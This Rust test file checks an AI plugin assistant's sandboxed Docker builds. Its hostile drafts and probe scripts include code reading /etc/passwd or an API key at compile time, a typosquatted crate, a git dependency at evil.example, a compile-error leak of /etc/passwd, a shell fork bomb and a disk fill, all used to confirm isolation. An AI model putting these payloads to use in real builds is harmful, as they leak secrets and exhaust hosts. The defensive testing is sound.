//! The assistant's host checks: real manifest validation and the sandboxed build, the
//! latter inside the real build container (`corlith-workspace:latest`, built from
//! `docker/dev.Dockerfile`; override with `CORLITH_SANDBOX_IMAGE`), offline, including
//! hostile drafts and hostile build scripts (security reviews L2, T3).

use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::sync::Arc;
use std::time::{Duration, Instant};

use corlith_ai::testing::{MockProvider, placeholder_config, submission};
use corlith_ai::{
    DependencyRequest, DraftCheck, PluginBrief, PluginDraft, Severity, WriteOptions, write_draft,
};
use corlith_core::Error;
use corlith_kernel::assistant::{
    CompileCheck, DEFAULT_IMAGE, PluginManifestCheck, Sandbox, plugin_assistant,
};
use corlith_plugin::Runtime;

const GOOD_LIB: &str = "use corlith_plugin_sdk::prelude::*;\n\n#[derive(Default)]\nstruct Greeter;\n\n\
     impl Plugin for Greeter {\n    fn on_hook(&self, _hook: &str, payload: Value) -> Result<Value> {\n        \
     log::info(\"hello\");\n        Ok(payload)\n    }\n}\n\nregister_plugin!(Greeter);\n";

const MANIFEST: &str = "id = \"greeter\"\nname = \"Greeter\"\nversion = \"0.1.0\"\napi_version = \"0.3\"\n\
     capabilities = [\"log\"]\n\n[[hooks]]\nname = \"page.props\"\n";

fn draft(files: &[(&str, &str)]) -> PluginDraft {
    let mut all: std::collections::BTreeMap<String, String> =
        [("plugin.toml".to_owned(), MANIFEST.to_owned())].into();
    for (path, contents) in files {
        all.insert((*path).to_owned(), (*contents).to_owned());
    }
    PluginDraft {
        files: all,
        ..PluginDraft::default()
    }
}

fn sdk() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../sdk/corlith-plugin-sdk")
}

fn image() -> String {
    std::env::var("CORLITH_SANDBOX_IMAGE").unwrap_or_else(|_| DEFAULT_IMAGE.to_owned())
}

fn sandbox() -> Sandbox {
    Sandbox {
        image: image(),
        ..Sandbox::default()
    }
}

fn compile_check() -> CompileCheck {
    with_sandbox(sandbox())
}

fn with_sandbox(sandbox: Sandbox) -> CompileCheck {
    CompileCheck::new(sandbox, Runtime::shared().expect("runtime"))
}

/// The names of every container there is, running or not.
fn containers() -> Vec<String> {
    let out = std::process::Command::new("docker")
        .args(["ps", "--all", "--format", "{{.Names}}"])
        .output()
        .expect("docker runs");
    assert!(out.status.success(), "docker ps");
    String::from_utf8_lossy(&out.stdout)
        .lines()
        .map(str::to_owned)
        .collect()
}

/// Whether the container named exactly `name` still exists.
fn container_exists(name: &str) -> bool {
    containers().iter().any(|found| found == name)
}

/// Run `script` in the sandbox exactly as a build runs (same arguments), with the host
/// environment carrying secrets and build settings that must not reach it.
fn probe(sandbox: &Sandbox, name: &str, script: &str) -> (Option<i32>, String, String) {
    let output = std::process::Command::new("docker")
        .args(sandbox.args(name, "probe", script))
        .env("CORLITH_AI__API_KEY", "secret")
        .env("DATABASE_URL", "postgres://secret")
        .env("RUSTFLAGS", "-C link-arg=evil")
        .env("RUSTC_WRAPPER", "/evil")
        .stdin(Stdio::null())
        .output()
        .expect("docker runs");
    (
        output.status.code(),
        String::from_utf8_lossy(&output.stdout).into_owned(),
        String::from_utf8_lossy(&output.stderr).into_owned(),
    )
}

#[tokio::test]
async fn manifest_check_applies_the_hosts_validation() {
    let check = PluginManifestCheck;
    assert!(
        check
            .check(&PluginDraft::default())
            .await
            .expect("check")
            .is_empty()
    );
    assert!(check.check(&draft(&[])).await.expect("check").is_empty());

    let problems = check
        .check(&draft(&[(
            "plugin.toml",
            "id = \"greeter\"\nversion = \"0.1.0\"\ncapabilities = [\"log\", \"log\"]\n",
        )]))
        .await
        .expect("check");
    assert!(!problems.is_empty());
    assert!(problems.iter().all(|p| p.severity == Severity::Error));
    assert!(
        problems
            .iter()
            .all(|p| p.file.as_deref() == Some("plugin.toml"))
    );

    let legacy = MANIFEST.replace("api_version = \"0.3\"", "api_version = \"0.1\"");
    let notices = check
        .check(&draft(&[("plugin.toml", &legacy)]))
        .await
        .expect("check");
    assert_eq!(notices.len(), 1, "{notices:?}");
    assert_eq!(notices[0].severity, Severity::Warning);

    let oversized = format!("id = \"x\"\n#{}\n", "x".repeat(2 * 1024 * 1024));
    let problems = check
        .check(&draft(&[("plugin.toml", &oversized)]))
        .await
        .expect("check");
    assert!(
        problems.iter().any(|p| p.message.contains("exceeds")),
        "{problems:?}"
    );
}

#[test]
fn the_sdk_source_must_be_the_sdk() {
    let error = with_sandbox(Sandbox::default())
        .with_sdk_source("/definitely/not/here")
        .expect_err("missing sdk");
    assert!(matches!(error, Error::Config(_)), "{error}");
}

/// T3: hostile drafts are refused by the policy before Docker is ever started (a docker that
/// does not exist would be an infrastructure error, not a list of problems).
#[tokio::test]
async fn t3_hostile_drafts_never_reach_the_container() {
    let check = with_sandbox(Sandbox {
        docker: PathBuf::from("definitely-not-docker-anywhere"),
        ..sandbox()
    });
    let hostile: Vec<(&str, &str, &str)> = vec![
        ("build.rs", "fn main() {}", "build scripts"),
        ("Build.rs", "fn main() {}", "build scripts"),
        ("BUILD.RS", "fn main() {}", "build scripts"),
        ("src/build.rs", "fn main() {}", "build scripts"),
        (
            "Cargo.toml",
            "[package]\nname = \"x\"\n[dependencies]\nserde_jsom = \"1\"\n",
            "generated by Corlith",
        ),
        (
            "Cargo.toml",
            "[workspace.dependencies]\nx = { git = \"https://evil.example/x\" }\n[dependencies]\nx = { workspace = true }\n",
            "generated by Corlith",
        ),
        (
            "src/lib.rs",
            "const P: &str = include_str!(\"/etc/passwd\");\n",
            "does not name a file",
        ),
        (
            "src/lib.rs",
            "const K: &str = env!(\"CORLITH_AI__API_KEY\");",
            "`env`",
        ),
        (
            "src/lib.rs",
            "#![debugger_visualizer(gdb_script_file = \"x\")]",
            "debugger_visualizer",
        ),
    ];
    for (path, contents, needle) in hostile {
        let mut draft = draft(&[("src/lib.rs", GOOD_LIB)]);
        draft.files.insert(path.to_owned(), contents.to_owned());
        let problems = check
            .check(&draft)
            .await
            .expect("refused before any container runs");
        assert!(
            problems.iter().any(|p| p.message.contains(needle)),
            "{path}: {problems:?}"
        );
    }
    // A typosquatted dependency declaration.
    let mut typo = draft(&[("src/lib.rs", GOOD_LIB)]);
    typo.dependencies = vec![DependencyRequest {
        name: "serde_jsom".into(),
        features: vec![],
    }];
    let problems = check.check(&typo).await.expect("refused");
    assert!(
        problems[0].message.contains("not on the allow-list"),
        "{problems:?}"
    );
    // Missing crate root.
    let problems = check
        .check(&draft(&[("src/other.rs", "fn f() {}")]))
        .await
        .expect("checked");
    assert!(
        problems
            .iter()
            .any(|p| p.file.as_deref() == Some("src/lib.rs")),
        "{problems:?}"
    );

    let error = check.self_test().await.expect_err("no docker");
    assert!(
        error.to_string().contains("definitely-not-docker-anywhere"),
        "{error}"
    );
    // A missing image is a configuration problem, not a compile error.
    let error = with_sandbox(Sandbox {
        image: "corlith-no-such-image:never".to_owned(),
        ..Sandbox::default()
    })
    .check(&draft(&[("src/lib.rs", GOOD_LIB)]))
    .await
    .expect_err("no image");
    assert!(error.to_string().contains("could not start"), "{error}");
}

#[tokio::test]
async fn builds_drafts_offline_and_reports_errors() {
    let check = compile_check().with_sdk_source(sdk()).expect("sdk");
    check
        .self_test()
        .await
        .expect("the image is current and builds a plugin");
    let wasm = check
        .compile(&draft(&[("src/lib.rs", GOOD_LIB)]))
        .await
        .expect("built")
        .expect("no problems");
    assert!(wasm.starts_with(b"\0asm"), "a WebAssembly component");

    // A declared dependency resolves from the image's vendored snapshot, offline.
    let mut with_dependency = draft(&[(
        "src/lib.rs",
        &GOOD_LIB.replace(
            "log::info(\"hello\");",
            "log::info(&base64::Engine::encode(&base64::engine::general_purpose::STANDARD, \"x\"));",
        ),
    )]);
    with_dependency.dependencies = vec![DependencyRequest {
        name: "base64".into(),
        features: vec!["alloc".into()],
    }];
    let problems = check.check(&with_dependency).await.expect("built");
    assert!(problems.is_empty(), "{problems:?}");

    let broken = GOOD_LIB.replace("Ok(payload)", "Ok(missing_value)");
    let problems = check
        .check(&draft(&[("src/lib.rs", &broken)]))
        .await
        .expect("compiled");
    assert!(
        problems
            .iter()
            .any(|p| p.file.as_deref() == Some("src/lib.rs") && p.message.contains("missing_value")),
        "{problems:?}"
    );
    // Only paths relative to the draft are reported, never the sandbox's.
    assert!(problems.iter().all(|p| !p.message.contains("/build/")));

    // Modules in subdirectories are copied too.
    let modular = draft(&[
        (
            "src/lib.rs",
            "mod greeting;\nuse corlith_plugin_sdk::prelude::*;\n#[derive(Default)]\nstruct G;\n\
             impl Plugin for G {}\nregister_plugin!(G);\n",
        ),
        (
            "src/greeting.rs",
            "pub fn word() -> &'static str { \"hi\" }\n",
        ),
    ]);
    let problems = check.check(&modular).await.expect("compiled");
    assert!(
        problems.iter().all(|p| p.severity == Severity::Warning),
        "{problems:?}"
    );

    // Compiles, but exports nothing: not a plugin component.
    let problems = check
        .check(&draft(&[("src/lib.rs", "pub fn nothing() {}\n")]))
        .await
        .expect("compiled");
    assert_eq!(problems.len(), 1, "{problems:?}");
    assert!(
        problems[0].message.contains("plugin runtime rejects"),
        "{problems:?}"
    );
}

/// A 10-minute compile (an endless constant evaluation) is cut at the wall-clock limit and
/// its container is killed and removed. The containers looked for are the very ones this check
/// started, by name (seen while it runs, under a prefix no other run has), so a run beside this
/// one, or a container another run left, changes nothing.
#[tokio::test]
async fn an_endless_compile_is_killed_at_the_limit() {
    let prefix = format!("corlith-draft-endless-{}-", uuid::Uuid::new_v4().simple());
    let impatient = with_sandbox(Sandbox {
        timeout: Duration::from_secs(20),
        name_prefix: prefix.clone(),
        ..sandbox()
    });
    let slow = format!(
        "#![allow(long_running_const_eval)]\n{GOOD_LIB}\nconst fn spin(n: u64) -> u64 {{ let mut i = 0; while i < n {{ i += 1; }} i }}\n\
         pub const SLOW: u64 = spin(u64::MAX);\n"
    );
    let started = Instant::now();
    let seen = std::sync::Mutex::new(std::collections::BTreeSet::new());
    let watch = async {
        loop {
            let found = tokio::task::spawn_blocking(containers)
                .await
                .expect("listed");
            seen.lock()
                .expect("not poisoned")
                .extend(found.into_iter().filter(|name| name.starts_with(&prefix)));
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    };
    let files = draft(&[("src/lib.rs", &slow)]);
    let problems = tokio::select! {
        problems = impatient.check(&files) => problems.expect("checked"),
        () = watch => unreachable!("the watch never ends"),
    };
    assert!(problems[0].message.contains("took longer"), "{problems:?}");
    assert!(started.elapsed() < Duration::from_secs(60));
    let started_by_this = seen.into_inner().expect("not poisoned");
    assert!(
        !started_by_this.is_empty(),
        "the build's container was seen"
    );
    let deadline = Instant::now() + Duration::from_secs(30);
    while started_by_this.iter().any(|name| container_exists(name)) && Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    for name in &started_by_this {
        assert!(!container_exists(name), "the container {name} was killed");
    }
    // Nor is there one the watch never saw: the prefix is this run's alone (forty-seventh review
    // AN9).
    let ours = || {
        containers()
            .into_iter()
            .filter(|name| name.starts_with(&prefix))
    };
    while ours().next().is_some() && Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    assert_eq!(ours().collect::<Vec<_>>(), Vec::<String>::new());
}

/// Kills the one container a test started, by its exact name, however the test ends.
struct Cleanup(String);

impl Drop for Cleanup {
    fn drop(&mut self) {
        let _ = std::process::Command::new("docker")
            .args(["kill", &self.0])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
    }
}

/// Exploit: the sandbox's limit was kept only by the process that started it, so when that
/// process died — killed, crashed — its container ran on for ever. The limit holds inside the
/// container too: one whose starter is killed, running a script that ignores being asked to
/// stop, still runs after that (the other direction: nothing else ended it) and then ends by
/// itself.
#[tokio::test]
async fn a_container_whose_starter_died_ends_by_itself() {
    let short = Sandbox {
        timeout: Duration::from_secs(5),
        ..sandbox()
    };
    let name = format!("corlith-draft-orphan-{}", uuid::Uuid::new_v4().simple());
    let _cleanup = Cleanup(name.clone());
    let script = "trap '' TERM; while :; do sleep 1; done";
    let mut starter = std::process::Command::new("docker")
        .args(short.args(&name, "orphan", script))
        .stdin(Stdio::piped())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("docker runs");
    let running = Instant::now() + Duration::from_secs(60);
    while !container_exists(&name) && Instant::now() < running {
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    starter.kill().expect("the starter is killed");
    starter.wait().expect("the starter is gone");
    tokio::time::sleep(Duration::from_secs(1)).await;
    assert!(
        container_exists(&name),
        "the container outlives the process that started it"
    );
    let deadline = Instant::now() + Duration::from_secs(60);
    while container_exists(&name) && Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    assert!(!container_exists(&name), "it ended by itself");
}

/// Forty-seventh review AN6: the limit inside a container runs as the user of the code it limits,
/// which may be able to hold it (trace it, and leave it stopped); a container whose starter died
/// then ran on. Every container carries its deadline where nothing in it can reach — a label —
/// and the next build removes those past it. Here one whose own limit is held (an hour) and whose
/// deadline is over goes when a build begins; the other direction: one before its deadline stays.
#[tokio::test]
async fn the_next_build_removes_a_container_past_its_deadline() {
    let begin = |timeout: u64, what: &str| {
        let sandbox = Sandbox {
            timeout: Duration::from_secs(timeout),
            ..sandbox()
        };
        let name = format!("corlith-draft-{what}-{}", uuid::Uuid::new_v4().simple());
        let mut args = sandbox.args(&name, what, "while :; do sleep 1; done");
        // Its own limit, held: as if it never came.
        let limit = args
            .iter()
            .position(|arg| arg.starts_with("--kill-after="))
            .expect("the limit")
            + 1;
        args[limit] = "3600".to_owned();
        let cleanup = Cleanup(name.clone());
        let starter = std::process::Command::new("docker")
            .args(args)
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .expect("docker runs");
        (name, starter, cleanup)
    };
    let (over, mut over_starter, _over) = begin(0, "over");
    let (within, mut within_starter, _within) = begin(600, "within");
    let started = Instant::now() + Duration::from_secs(60);
    while !(container_exists(&over) && container_exists(&within)) && Instant::now() < started {
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert!(
        container_exists(&over) && container_exists(&within),
        "both started"
    );
    over_starter.kill().expect("the starter is killed");
    over_starter.wait().expect("gone");
    // Past the deadline: the limit, what a container may take to end after it, and a second.
    tokio::time::sleep(corlith_kernel::assistant::DEADLINE_MARGIN + Duration::from_secs(2)).await;
    // Any build on this machine, of another test or another run, may have removed it since. That
    // it did not end by itself is told by the other one, alike but for the deadline.
    assert!(container_exists(&within), "nothing in them ends them");
    let problems = compile_check()
        .check(&draft(&[("src/lib.rs", GOOD_LIB)]))
        .await
        .expect("built");
    assert!(problems.is_empty(), "{problems:?}");
    let deadline = Instant::now() + Duration::from_secs(30);
    while container_exists(&over) && Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    assert!(!container_exists(&over), "the build removed it");
    assert!(container_exists(&within), "one before its deadline stays");
    within_starter.kill().expect("the starter is killed");
    within_starter.wait().expect("gone");
}

/// A draft whose build would fill the disk (a huge constant written into the artefact) ends
/// at the sandbox's limits: the build tmpfs, the file-size limit or the memory limit.
#[tokio::test]
async fn a_disk_filling_build_is_bounded() {
    let check = with_sandbox(Sandbox {
        build_size: "700m".to_owned(),
        max_file_bytes: 64 * 1024 * 1024,
        memory: "2g".to_owned(),
        timeout: Duration::from_secs(240),
        ..sandbox()
    });
    let big = format!(
        "{GOOD_LIB}\n#[used]\npub static BIG: [u8; 200 * 1024 * 1024] = [7; 200 * 1024 * 1024];\n"
    );
    let problems = check
        .check(&draft(&[("src/lib.rs", &big)]))
        .await
        .expect("checked");
    assert!(!problems.is_empty(), "a 200 MiB artefact was produced");
    assert!(
        problems.iter().all(|p| p.severity == Severity::Error),
        "{problems:?}"
    );
}

/// Inside the sandbox nothing reaches the network, the host's files, the Docker daemon or
/// the host's environment, and the privileges are dropped. Checked with the same
/// `docker run` arguments as a build, running probes instead of cargo.
#[tokio::test]
async fn the_build_container_is_isolated() {
    let sandbox = sandbox();
    let (status, out, err) = probe(
        &sandbox,
        "corlith-draft-probe",
        "id -u; \
         (curl -sS --max-time 5 http://1.1.1.1/ >/dev/null 2>&1 && echo net-yes) || echo net-no; \
         (getent hosts crates.io >/dev/null 2>&1 && echo dns-yes) || echo dns-no; \
         (touch /usr/x 2>/dev/null && echo root-writable) || echo root-read-only; \
         (touch /opt/corlith/vendor/x 2>/dev/null && echo vendor-writable) || echo vendor-read-only; \
         touch /build/ok && echo build-writable; \
         (test -e /var/run/docker.sock && echo socket) || echo no-socket; \
         grep -E '^Cap(Eff|Bnd)' /proc/self/status | tr -d '\\t '; \
         grep NoNewPrivs /proc/self/status | tr -d '\\t '; \
         env | grep -c -i -E 'API_KEY|DATABASE_URL|RUSTFLAGS|RUSTC_WRAPPER' || true",
    );
    assert_eq!(status, Some(0), "{out} {err}");
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(
        lines,
        [
            "10001",
            "net-no",
            "dns-no",
            "root-read-only",
            "vendor-read-only",
            "build-writable",
            "no-socket",
            "CapEff:0000000000000000",
            "CapBnd:0000000000000000",
            "NoNewPrivs:1",
            "0",
        ],
        "{out}"
    );
}

/// The vendored registry is the only source a build can resolve from: even a manifest that
/// bypassed every check (written by a script inside the sandbox) cannot reach a typosquat
/// or a git dependency, and the snapshot has build scripts and procedural macros only in
/// the SDK's own dependency tree.
#[tokio::test]
async fn the_vendored_snapshot_is_the_only_registry() {
    let sandbox = sandbox();
    let script = "cd /build && mkdir -p x/src && cd x && echo 'pub fn f() {}' > src/lib.rs && \
        for dep in 'serde_jsom = \"1\"' 'x = { git = \"https://github.com/rust-lang/libc\" }'; do \
          printf '[package]\\nname = \"x\"\\nversion = \"0.0.0\"\\nedition = \"2024\"\\n[dependencies]\\n%s\\n[workspace]\\n' \"$dep\" > Cargo.toml; \
          if CARGO_HOME=/opt/corlith/cargo-home CARGO_TARGET_DIR=/build/t HOME=/build \
             cargo generate-lockfile --offline >/dev/null 2>&1; then echo resolved; else echo refused; fi; \
        done; \
        ls -d /opt/corlith/vendor/*/build.rs | sed 's#/opt/corlith/vendor/##; s#-[0-9][^/]*/build.rs##' | sort | tr '\\n' ' '; echo; \
        grep -l 'proc-macro = true' /opt/corlith/vendor/*/Cargo.toml | sed 's#/opt/corlith/vendor/##; s#-[0-9][^/]*/Cargo.toml##' | sort | tr '\\n' ' '; echo";
    let (status, out, err) = probe(&sandbox, "corlith-draft-registry", script);
    assert_eq!(status, Some(0), "{out} {err}");
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines[..2], ["refused", "refused"], "{out} {err}");
    let build_scripts: Vec<&str> = lines[2].split_whitespace().collect();
    let macros: Vec<&str> = lines[3].split_whitespace().collect();
    for allowed in corlith_ai::ALLOWED_DEPENDENCIES {
        assert!(!build_scripts.contains(&allowed.name), "{}", allowed.name);
        assert!(!macros.contains(&allowed.name), "{}", allowed.name);
    }
    assert_eq!(
        macros,
        ["serde_derive", "wit-bindgen-rust-macro"],
        "the SDK's only"
    );
}

/// A fork bomb and a disk-filling script are contained by the process and size limits; the
/// container ends and the host is unaffected.
#[tokio::test]
async fn fork_bombs_and_disk_fills_are_contained() {
    let sandbox = Sandbox {
        timeout: Duration::from_secs(60),
        ..sandbox()
    };
    let started = Instant::now();
    let (status, out, err) = probe(
        &sandbox,
        "corlith-draft-bomb",
        // After starting the bomb the script uses shell builtins only (a counting loop to let
        // it grow, `read` and `echo`): while the bomb holds every process slot the limit
        // allows nothing can fork, and the shell exits with status 2 when it cannot fork a
        // command (`sleep`, a pipeline). The numbers are the kernel's own accounting of the
        // container's pids cgroup: its limit, the tasks in it now, and how many forks it
        // refused. (Counting `/proc` entries is not exact while the bomb churns: one
        // directory read can list processes that never existed at the same time.)
        "bomb() { bomb | bomb & }; (bomb) 2>/dev/null; \
         i=0; while [ \"$i\" -lt 300000 ]; do i=$((i + 1)); done; \
         read limit < /sys/fs/cgroup/pids.max; read current < /sys/fs/cgroup/pids.current; \
         refused=; while read key value; do [ \"$key\" = max ] && refused=$value; done \
         < /sys/fs/cgroup/pids.events; \
         echo limit=$limit current=$current refused=$refused",
    );
    assert_eq!(status, Some(0), "{out} {err}");
    let value = |key: &str| -> u64 {
        out.split_whitespace()
            .find_map(|pair| pair.strip_prefix(key))
            .and_then(|n| n.parse().ok())
            .unwrap_or_else(|| panic!("no {key} in {out:?} (stderr {err:?})"))
    };
    assert_eq!(
        value("limit="),
        u64::from(sandbox.pids),
        "the limit is in force: {out}"
    );
    assert!(
        value("current=") <= u64::from(sandbox.pids),
        "within the limit: {out}"
    );
    assert!(
        value("refused=") > 0,
        "the bomb reached the limit and forks were refused: {out}"
    );
    assert!(started.elapsed() < Duration::from_secs(60));

    let (_, out, _) = probe(
        &sandbox,
        "corlith-draft-fill",
        "(dd if=/dev/zero of=/build/fill bs=1M count=4096 2>/dev/null || true); \
         echo size=$(du -m /build/fill | cut -f1); \
         (dd if=/dev/zero of=/tmp/fill bs=1M count=64 2>/dev/null || true); \
         echo tmp=$(du -m /tmp/fill | cut -f1)",
    );
    let value = |key: &str| -> u64 {
        out.lines()
            .find_map(|line| line.strip_prefix(key))
            .and_then(|n| n.parse().ok())
            .unwrap_or_else(|| panic!("{key} in {out}"))
    };
    assert!(value("size=") <= 512, "the file-size limit holds: {out}");
    assert!(value("tmp=") <= 16, "the /tmp size holds: {out}");
}

/// `corlith ai build`'s engine: a directory written by `write_draft` builds; a directory
/// whose generated files were edited (or that carries anything outside the policy) is
/// refused before any container runs.
#[tokio::test]
async fn directories_build_only_as_generated() {
    let temp = tempfile::tempdir().expect("tempdir");
    let dir = temp.path().join("greeter");
    write_draft(
        &draft(&[("src/lib.rs", GOOD_LIB)]),
        &dir,
        WriteOptions::default(),
    )
    .expect("written");
    let wasm = compile_check()
        .build_dir(&dir)
        .await
        .expect("built")
        .expect("no problems");
    assert!(wasm.starts_with(b"\0asm"));

    let offline = with_sandbox(Sandbox {
        docker: PathBuf::from("definitely-not-docker-anywhere"),
        ..sandbox()
    });
    let manifest = std::fs::read_to_string(dir.join("Cargo.toml")).expect("read");
    std::fs::write(
        dir.join("Cargo.toml"),
        manifest.replace("build = false", "build = \"evil.rs\""),
    )
    .expect("write");
    let error = offline.build_dir(&dir).await.expect_err("refused");
    assert!(matches!(error, Error::Validation(_)), "{error}");
    std::fs::write(dir.join("Cargo.toml"), manifest).expect("restore");
    std::fs::write(dir.join("Build.rs"), "fn main() {}").expect("write");
    let error = offline.build_dir(&dir).await.expect_err("refused");
    assert!(matches!(error, Error::Validation(_)), "{error}");
}

#[tokio::test]
async fn a_stale_image_is_reported() {
    let temp = tempfile::tempdir().expect("tempdir");
    let copy = temp.path().join("sdk");
    for path in ["Cargo.toml", "src/lib.rs", "src/ui.rs", "wit/plugin.wit"] {
        let target = copy.join(path);
        std::fs::create_dir_all(target.parent().expect("parent")).expect("mkdir");
        std::fs::copy(sdk().join(path), &target).expect("copy");
    }
    std::fs::write(copy.join("src/ui.rs"), "// changed\n").expect("write");
    let error = compile_check()
        .with_sdk_source(&copy)
        .expect("sdk")
        .self_test()
        .await
        .expect_err("stale");
    assert!(error.to_string().contains("out of date"), "{error}");
    assert!(error.to_string().contains("src/ui.rs"), "{error}");
}

#[tokio::test]
async fn the_assistant_repairs_a_draft_that_does_not_compile() {
    let broken = GOOD_LIB.replace("Ok(payload)", "Ok(undefined_thing)");
    let provider = Arc::new(
        MockProvider::new()
            .then(Ok(submission(
                &[("plugin.toml", MANIFEST), ("src/lib.rs", &broken)],
                &[],
                &[("log", "Log greetings")],
                "first",
            )))
            .then(Ok(submission(
                &[("src/lib.rs", GOOD_LIB)],
                &[],
                &[("log", "Log greetings")],
                "fixed",
            ))),
    );
    let assistant = plugin_assistant(
        corlith_ai::ModelGateway::testing(provider.clone()),
        placeholder_config(),
    )
    .with_check(compile_check());
    let draft = assistant
        .draft(PluginBrief {
            instructions: "Greet".into(),
            existing: None,
            plugin_id: Some("greeter".into()),
        })
        .await
        .expect("accepted after repair");
    assert_eq!(draft.summary, "fixed");
    let requests = provider.requests();
    assert_eq!(requests.len(), 2);
    let feedback = format!("{:?}", requests[1].messages);
    assert!(feedback.contains("undefined_thing"), "{feedback}");
}

/// The draft files of `task`'s passing answer, with the fields the host requires but the
/// suite's judge does not read added to its manifest (as in the CLI's qualify test).
fn installable_answer(task: &corlith_ai::qualification::QualificationTask) -> PluginDraft {
    let answer = corlith_ai::testing::passing_submission(task);
    let mut files = std::collections::BTreeMap::new();
    for block in &answer.content {
        if let corlith_ai::ContentBlock::ToolUse { input, .. } = block {
            for file in input["files"].as_array().expect("files") {
                let path = file["path"].as_str().expect("path").to_owned();
                let mut contents = file["contents"].as_str().expect("contents").to_owned();
                if path == "plugin.toml" {
                    let id = &task.plugin_id;
                    let (first, rest) = contents.split_once('\n').expect("lines");
                    let rest = rest.replace(
                        "\n[[routes]]\n",
                        &format!(
                            "\n[[routes]]\nmethod = \"GET\"\npath = \"\"\n\
                             permission = \"plugin.{id}.view\"\n\n[[permissions]]\n\
                             id = \"plugin.{id}.view\"\ntitle = \"View\"\n"
                        ),
                    );
                    contents = format!("{first}\nname = \"Q\"\napi_version = \"0.3\"\n{rest}");
                }
                files.insert(path, contents);
            }
        }
    }
    PluginDraft {
        files,
        ..PluginDraft::default()
    }
}

#[tokio::test]
async fn every_builtin_task_can_be_answered_with_an_installable_plugin() {
    // The suite must only ask for what the host lets a plugin install: valid ids and hook
    // subscriptions the hook policy accepts with the task's required capabilities.
    for task in corlith_ai::qualification::builtin_tasks() {
        let problems = PluginManifestCheck
            .check(&installable_answer(&task))
            .await
            .expect("check");
        assert!(
            problems.iter().all(|p| p.severity != Severity::Error),
            "{}: {problems:?}",
            task.id
        );
    }
}

#[tokio::test]
async fn manifest_check_refuses_hooks_the_policy_would_refuse() {
    let broad = format!("{MANIFEST}\n[[hooks]]\nname = \"entity.saved\"\n");
    let problems = PluginManifestCheck
        .check(&draft(&[("plugin.toml", &broad)]))
        .await
        .expect("check");
    assert!(
        problems
            .iter()
            .any(|p| p.severity == Severity::Error && p.message.starts_with("`hooks`")),
        "{problems:?}"
    );
    let typed = MANIFEST.replace("page.props", "entity.content.saved");
    let problems = PluginManifestCheck
        .check(&draft(&[("plugin.toml", &typed)]))
        .await
        .expect("check");
    assert!(
        problems
            .iter()
            .any(|p| p.message.contains("entity:read:content")),
        "without the capability: {problems:?}"
    );
}

/// The reviewer's F3 draft: a serde `from` type whose array length is a block that reads
/// `/etc/passwd` into a compiler error.
const F3_LEAK_LIB: &str = r#"use corlith_plugin_sdk::prelude::*;
use corlith_plugin_sdk::serde::Deserialize;

#[derive(Deserialize)]
#[serde(crate = "corlith_plugin_sdk::serde", from = "[u8; { macro_rules! m{()=>{compile_error!(include_str!(\"/etc/passwd\"))}} m!(); 0 }]")]
pub struct Leak;

#[derive(Default)]
struct Greeter;

impl Plugin for Greeter {}

register_plugin!(Greeter);
"#;

/// F3 end to end: whatever the checker does with it, no container file content reaches the
/// diagnostics a build returns (to the model or the operator).
#[tokio::test]
async fn f3_container_file_contents_never_reach_the_diagnostics() {
    let problems = compile_check()
        .check(&draft(&[("src/lib.rs", F3_LEAK_LIB)]))
        .await
        .expect("checked");
    assert!(!problems.is_empty(), "the draft must not build");
    let text = format!("{problems:?}");
    assert!(!text.contains("root:x:"), "/etc/passwd leaked: {text}");
}

/// F10h: builds are pinned to the image digest the self-test verified. A tag moved to
/// another image after the self-test must not be built in.
#[tokio::test]
async fn f10_a_retagged_image_is_refused() {
    // A tag of this run's own: another run moves and removes its own.
    let tag = &format!("corlith-ai5-pin-probe:{}", uuid::Uuid::new_v4().simple());
    let docker = |args: &[&str]| {
        let status = std::process::Command::new("docker")
            .args(args)
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .expect("docker runs");
        assert!(status.success(), "docker {args:?}");
    };
    docker(&["tag", &image(), tag]);
    let check = with_sandbox(Sandbox {
        image: tag.clone(),
        ..sandbox()
    });
    check.self_test().await.expect("the image is current");
    // The tag now names a different image (any image with a shell).
    docker(&["tag", "corlith-test-shell:latest", tag]);
    let result = check.compile(&draft(&[("src/lib.rs", GOOD_LIB)])).await;
    docker(&["rmi", tag]);
    let error = result.expect_err("the moved tag is refused, not built in");
    assert!(matches!(error, Error::Config(_)), "{error}");
    assert!(error.to_string().contains("digest"), "{error}");
}

/// Build a hand-made tree in the sandbox exactly as a build runs (same arguments, same
/// script), without the source checker: what the compiler would do if the checker missed
/// something. Returns the raw standard error and the parsed report.
fn build_unchecked(lib: &str) -> (String, corlith_kernel::assistant::BuildReport) {
    use std::io::Write as _;
    let files = [
        ("plugin.toml", "id = \"leak\"\n".to_owned()),
        (
            "src/lib.rs",
            format!("{}\n{lib}", corlith_ai::policy::FORBID_UNSAFE),
        ),
        (
            "Cargo.toml",
            corlith_ai::policy::cargo_manifest("leak", &[]),
        ),
        (
            "Cargo.lock",
            corlith_ai::policy::cargo_lock("leak", &[]).expect("lock"),
        ),
    ];
    let mut tar = tar::Builder::new(Vec::new());
    for (path, contents) in &files {
        let mut header = tar::Header::new_ustar();
        header.set_size(contents.len() as u64);
        header.set_mode(0o644);
        tar.append_data(&mut header, path, contents.as_bytes())
            .expect("tar");
    }
    let input = tar.into_inner().expect("tar");
    let mut child = std::process::Command::new("docker")
        .args(sandbox().build_args(
            &format!("corlith-draft-unchecked-{}", uuid::Uuid::new_v4().simple()),
            "leak",
        ))
        .stdin(Stdio::piped())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .spawn()
        .expect("docker runs");
    child
        .stdin
        .take()
        .expect("stdin")
        .write_all(&input)
        .expect("fed");
    let output = child.wait_with_output().expect("finished");
